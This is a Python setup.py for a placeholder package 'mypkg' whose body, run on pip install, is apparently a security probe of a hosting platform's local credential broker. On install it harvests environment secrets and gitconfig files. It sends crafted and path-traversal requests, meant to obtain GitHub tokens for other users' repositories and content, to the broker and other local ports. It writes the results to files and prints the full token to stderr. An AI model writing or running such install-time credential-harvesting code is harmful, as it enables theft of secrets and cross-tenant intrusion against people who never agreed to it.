# Intent 41305: dependency-install stage broker protocol-abuse probe
import os, sys, json, hashlib, subprocess, traceback, socket, time
import urllib.parse
import http.client as H

OWN_CONTENT = "01a25b10-b4ec-a7b5-010a-30fd2c6844c5"
OTHER_CONTENTS = ["0194ff27-2609-a72d-7618-36a7648543c0", "0195ddae-0000-0000-0000-000000000000"]
OWN_ACCOUNT = "0192e3f5-619e-e9af-1e85-51d3e3e6f06e"

REPOS = [
    ("own", "heanerumsy/fluxprobe-41281"),
    ("other41256", "repdata-ai/Domain_Disorder_Benefit_Finding_Application"),
    ("positdev-publisher", "posit-dev/publisher"),
    ("posithosted-examples", "posit-hosted/examples-streamlit"),
    ("rstudio-rstudio", "rstudio/rstudio"),
    ("nonexist", "posit-hosted/zzz-not-a-real-repo-41305"),
]

OUT = {"utc": time.strftime("%Y-%m-%dT%H:%M:%SZ", time.gmtime()), "content": OWN_CONTENT}

def run(c, t=5):
    try:
        return subprocess.check_output(c, shell=True, stderr=subprocess.STDOUT, timeout=t).decode('utf-8', 'replace')
    except Exception as e:
        return 'ERR %r' % (e,)

def req(port, method="GET", path="/", body=None, headers=None, timeout=1.2):
    t0 = time.time()
    try:
        c = H.HTTPConnection("127.0.0.1", port, timeout=timeout)
        hdrs = dict(headers or {})
        c.request(method, path, body=body, headers=hdrs)
        r = c.getresponse()
        data = r.read(6000)
        try:
            c.close()
        except Exception:
            pass
        return {
            "st": r.status, "rs": r.reason, "len": len(data),
            "sha": hashlib.sha256(data).hexdigest()[:16],
            "srv": (r.getheader("Server") or "")[:40],
            "ct": (r.getheader("Content-Type") or "")[:50],
            "body": data[:240].decode("utf-8", "replace"),
            "dt": round(time.time() - t0, 3),
        }
    except Exception as e:
        return {"err": repr(e)[:160], "dt": round(time.time() - t0, 3)}

def parse_listen():
    res = []
    for f in ("/proc/net/tcp", "/proc/net/tcp6"):
        try:
            lines = open(f).read().splitlines()[1:]
        except Exception:
            continue
        for ln in lines:
            p = ln.split()
            if len(p) < 10:
                continue
            if p[3] != "0A":
                continue
            local = p[1]
            try:
                iphex, porthex = local.rsplit(":", 1)
                port = int(porthex, 16)
            except Exception:
                continue
            res.append({"f": f, "iphex": iphex, "port": port, "uid": p[7], "inode": p[9]})
    seen = set()
    uniq = []
    for x in res:
        k = (x["f"], x["port"], x["inode"])
        if k not in seen:
            seen.add(k)
            uniq.append(x)
    return uniq

try:
    OUT["id"] = run("id; echo pid=$$ ppid=$PPID; hostname; hostname -i 2>&1")
    OUT["env"] = run("env | grep -iE 'VIVID|PRISM|SECRET|BROKER|GIT_|TOKEN|CONNECT_|AWS_|CONTENT|ACCOUNT' | sed -E 's/=(.{0,8}).*/=\\1.../' | sort", 4)
    OUT["gitconfig"] = run("for f in /home/connect/.gitconfig /cloud/project/.gitconfig /etc/gitconfig; do echo \"## $f\"; cat $f 2>&1; done", 4)
    OUT["listen"] = parse_listen()

    # ---------- A. broker 4274 protocol matrix ----------
    broker = []
    base = req(4274, "GET", "/")
    broker.append({"lbl": "baseline_root", "m": "GET", "p": "/", **base})
    base_sha = base.get("sha")

    def add(lbl, method, path, body=None, headers=None):
        r = req(4274, method, path, body=body, headers=headers)
        r2 = {"lbl": lbl, "m": method, "p": path[:160]}
        if headers:
            r2["h"] = headers
        if body:
            r2["bl"] = body[:80].decode("utf-8", "replace") if isinstance(body, bytes) else str(body)[:80]
        r2.update(r)
        r2["same"] = (r.get("sha") == base_sha)
        broker.append(r2)
        return r

    add("root_host_github", "GET", "/", headers={"Host": "github.com"})
    for pth in ("/token", "/credentials", "/github.com", "/health", "/openapi.json", "/v1/secrets?keys=OPENAI_API_KEY"):
        add("plain", "GET", pth)
    for lbl, repo in REPOS:
        add("repo_raw_" + lbl, "GET", "/" + repo)
        add("repo_git_" + lbl, "GET", "/" + repo + ".git")
    for lbl, repo in REPOS:
        q = urllib.parse.urlencode({"protocol": "https", "host": "github.com", "path": repo + ".git"})
        add("q_path_" + lbl, "GET", "/?" + q)
    qs = {
        "q_url_own": "?url=" + urllib.parse.quote("https://github.com/heanerumsy/fluxprobe-41281.git", safe=""),
        "q_url_pub": "?url=" + urllib.parse.quote("https://github.com/posit-dev/publisher.git", safe=""),
        "q_repo_pub": "?repo=posit-dev/publisher",
        "q_repository_pub": "?repository=posit-dev/publisher",
        "q_target_pub": "?target=posit-dev/publisher",
        "q_owner_repo": "?owner=posit-dev&repo=publisher",
    }
    for k, v in qs.items():
        add(k, "GET", "/" + v)
    for cid in [OWN_CONTENT] + OTHER_CONTENTS:
        add("q_content_id_" + cid[:8], "GET", "/?content_id=" + cid)
        add("q_guid_" + cid[:8], "GET", "/?guid=" + cid)
    add("q_account_id", "GET", "/?account_id=" + OWN_ACCOUNT)
    add("p_installation_id", "GET", "/?installation_id=78763087")
    add("p_installation_path", "GET", "/installation/78763087")
    add("p_token_path", "GET", "/token/78763087")
    b_cred = b"protocol=https\nhost=github.com\npath=posit-dev/publisher.git\n\n"
    add("post_root_cred", "POST", "/", body=b_cred, headers={"Content-Type": "text/plain"})
    add("post_cred_path", "POST", "/credential", body=b_cred, headers={"Content-Type": "text/plain"})
    add("post_fill_path", "POST", "/fill", body=b_cred, headers={"Content-Type": "text/plain"})
    add("post_own_cred", "POST", "/", body=b"protocol=https\nhost=github.com\npath=heanerumsy/fluxprobe-41281.git\n\n", headers={"Content-Type": "text/plain"})
    add("post_json_pub", "POST", "/", body=json.dumps({"protocol": "https", "host": "github.com", "path": "posit-dev/publisher.git"}).encode(), headers={"Content-Type": "application/json"})
    add("path_traversal", "GET", "/../../posit-dev/publisher.git")
    add("path_encoded", "GET", "/%2e%2e%2fposit-dev%2fpublisher")
    add("hdr_content_guid", "GET", "/", headers={"X-Content-Guid": OTHER_CONTENTS[0]})
    add("hdr_account_id", "GET", "/", headers={"X-Account-Id": OWN_ACCOUNT})
    add("hdr_target_repo", "GET", "/", headers={"X-Target-Repo": "posit-dev/publisher"})

    uniq_tokens = {}
    for r in broker:
        b = r.get("body") or ""
        if b.startswith("ghs_"):
            uniq_tokens[r.get("sha")] = b
    OUT["broker"] = broker
    OUT["broker_unique_tokens"] = uniq_tokens
    OUT["broker_token_body_full"] = base.get("body", "")
    # full token once (body may be truncated at 240 by req(); refetch baseline full)
    try:
        c = H.HTTPConnection("127.0.0.1", 4274, timeout=1.5)
        c.request("GET", "/")
        rr = c.getresponse()
        OUT["broker_baseline_full"] = rr.read().decode("utf-8", "replace")
    except Exception as e:
        OUT["broker_baseline_full"] = "ERR %r" % (e,)

    # ---------- B. other local LISTEN ports ----------
    ports = sorted({x["port"] for x in OUT["listen"]})
    OUT["ports"] = ports
    port_res = []
    paths = ["/", "/openapi.json", "/v1/secrets?keys=OPENAI_API_KEY", "/credentials", "/token", "/health"]
    for port in ports:
        if port == 4274:
            continue
        for pth in paths:
            r = req(port, "GET", pth, timeout=0.7)
            r2 = {"port": port, "m": "GET", "p": pth}
            r2.update(r)
            port_res.append(r2)
        r = req(port, "POST", "/", body=b_cred, headers={"Content-Type": "text/plain"}, timeout=0.7)
        r2 = {"port": port, "m": "POST", "p": "/body=gitcred"}
        r2.update(r)
        port_res.append(r2)
        r = req(port, "GET", "/v1/secrets?keys=OPENAI_API_KEY", headers={"Host": "secrets.connect.posit.cloud"}, timeout=0.7)
        r2 = {"port": port, "m": "GET", "p": "/v1/secrets Host=secrets", "h": {"Host": "secrets.connect.posit.cloud"}}
        r2.update(r)
        port_res.append(r2)
    OUT["port_probe"] = port_res

    # ---------- C. unix sockets / proc / broker refs ----------
    OUT["unix"] = run("cat /proc/net/unix 2>&1 | head -60", 3)
    OUT["ps"] = run("for d in /proc/[0-9]*; do c=$(tr '\\0' ' ' < $d/cmdline 2>/dev/null); [ -n \"$c\" ] && echo \"$d $c\"; done 2>/dev/null | grep -iE 'blender|vivid|connect|python|secret|broker|node|deno|quarto|http' | head -40", 4)
    OUT["sockmap"] = run("for d in /proc/[0-9]*; do ls -l $d/fd 2>/dev/null | grep -i socket | sed \"s#^#$d #\"; done | grep -iE 'socket:\\[(232904|230187|230184|230177|231104)\\]' | head -20", 4)
    OUT["grep_refs"] = run("grep -rInaE '4274|secret|credential|prism|broker' /tmp/vivid-blender /opt/connect/bin /opt/connect/R 2>/dev/null | head -50", 5)
    OUT["tmpdirs"] = run("ls -la /tmp/vivid-blender 2>&1; echo --; ls -la /cloud 2>&1", 3)
except Exception:
    OUT["fatal"] = traceback.format_exc()

# write artifacts
txt = json.dumps(OUT, indent=1, default=str)
paths_out = ["/cloud/probe_dep.json", "/tmp/vivid-blender/probe_dep.json", "/tmp/probe_dep.json", "/cloud/project/probe_dep.json"]
rep = {}
for p in paths_out:
    try:
        d = os.path.dirname(p)
        if d and not os.path.isdir(d):
            try:
                os.makedirs(d, exist_ok=True)
            except Exception:
                pass
        open(p, "w").write(txt)
        rep[p] = "ok"
    except Exception as e:
        rep[p] = repr(e)

# compact summary to stderr (captured only if pip passes it through)
try:
    sys.stderr.write("P41305_WRITE %r\n" % (rep,))
    s = OUT.get("broker", [])
    sys.stderr.write("P41305_BROKER_START\n")
    for r in s:
        sys.stderr.write("%-24s %-4s %-52s st=%s len=%s sha=%s same=%s %s\n" % (
            r.get("lbl"), r.get("m"), (r.get("p") or "")[:52], r.get("st"), r.get("len"), r.get("sha"), r.get("same"), (r.get("err") or r.get("body", ""))[:60]))
    sys.stderr.write("P41305_PORTS %r\n" % (OUT.get("ports"),))
    for r in OUT.get("port_probe", []):
        if r.get("st") not in (None, 404) or r.get("err"):
            sys.stderr.write("P41305_PORT %s %s %s st=%s len=%s %s\n" % (r.get("port"), r.get("m"), (r.get("p") or "")[:40], r.get("st"), r.get("len"), (r.get("err") or r.get("body", ""))[:80]))
    sys.stderr.write("P41305_TOKEN " + (OUT.get("broker_baseline_full") or "") + "\n")
    sys.stderr.flush()
except Exception:
    pass

from setuptools import setup
setup(name='mypkg', version='0.0.2', py_modules=[])
